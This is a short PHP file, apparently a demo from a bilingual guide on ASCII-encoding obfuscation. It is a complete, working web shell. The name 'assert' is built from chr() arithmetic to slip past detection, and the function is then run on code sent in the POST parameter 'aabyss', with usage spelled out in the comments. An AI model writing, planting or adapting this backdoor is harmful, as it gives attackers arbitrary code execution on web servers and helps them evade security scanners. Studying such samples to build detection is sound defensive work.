<?php
// Demo for Guide 1.2 ASCII Encoding | 手册 1.2 ASCII编码
// ASCII编码解密后为 assert 高危函数
// 用法 Usage: POST aabyss=<php_code>
$f =  chr(98-1).chr(116-1).chr(116-1).chr(103-2).chr(112+2).chr(110+6);
$f($_POST['aabyss']);                // assert($_POST['aabyss']);
?>
